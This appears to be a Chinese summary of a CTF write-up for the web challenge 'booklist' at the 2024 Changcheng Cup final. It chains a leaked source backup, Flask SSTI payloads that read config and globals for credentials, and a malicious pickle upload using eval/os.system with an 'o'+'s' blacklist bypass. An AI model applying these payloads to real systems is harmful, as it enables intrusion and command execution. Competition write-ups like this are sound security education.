---
赛事: 长城杯
届次: 第二届（暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 决赛
题目: booklist
方向: Web安全
来源: https://asal1n.github.io/2025/05/04/2025 CCB final
抓取时间: 2026-12-13
完整度: 摘要
---

# booklist · 长城杯 2024 决赛

## 题面

决赛 day1 CTF 环节的 Web 题。Python/Flask 应用，一个「书单」管理站。

## 漏洞一：`/backup` 源码泄露

直接访问 `/backup` 就能下载到**整站源码**。源码里能读到：

- 登录校验逻辑（知道怎么绕）
- 上传路由的路径与文件名处理
- 一个明显的反序列化调用点

## 漏洞二：`/404` 的 SSTI

`/404` 路由的写法有问题 ——「模板渲染不是这样子写的」，属于把用户输入直接拼进模板，形成 **SSTI**。

**关键细节（踩坑记录）**：payload 的起始点必须是 `error`，用其他入口会报错。作者原话「本来想直接 rce 的，但是搞了半天也没成功」，说明 `error` 这条链只能读到全局变量，不能直接命令执行。

通过 SSTI 拿到 Flask 的全局变量后，得到账号密码：

```jinja
{{ config }}
{{ self.__init__.__globals__ }}
```

## 漏洞三：任意文件上传 → pickle 反序列化 RCE

拿到账号密码登录后，用**任意文件上传**把 pickle 文件传到 `books` 目录，服务端某处会 `pickle.load` 它。

生成恶意 pickle：

```python
import pickle

class A():
    def __reduce__(self):
        return (eval, ("__import__('o'+'s').system('ls / > ./static/img/ls')",))

a = A()
with open("./test.pkl", "wb") as f:
    pickle.dump(a, f)
```

注意 `'o'+'s'` 的字符串拆写 —— 源码里对上传文件的**内容**可能有 `os` 关键字黑名单，拆成 `'o'+'s'` 绕过静态匹配。

## 利用链

1. `GET /backup` → 下载源码，读登录逻辑与上传路径
2. `GET /404?...` → SSTI 读 `config` / `__globals__` → 拿到账号密码
3. 登录 → 上传 `test.pkl` 到 `books/`
4. 触发反序列化 → 执行 `ls / > ./static/img/ls`
5. `GET /static/img/ls` → 看到根目录列表，找到 flag 路径
6. 改 payload 为 `cat /flag > ./static/img/flag`，重复上传 → 读 flag

## 状态

`完整度: 摘要` —— 三个漏洞点、SSTI 起点限制、pickle payload 全部有原文依据；但**具体路由参数、上传字段名、flag 路径**未公开。官方 Release 的 10 个 asset 里没有 `booklist`，仓库根也只有 `README.md` + `whoami`。

## 参考

- asal1n《2025 长城杯 final》 <https://asal1n.github.io/2025/05/04/2025 CCB final>（2025-05-04，booklist 三漏洞链完整记录，含截图与 pickle payload）
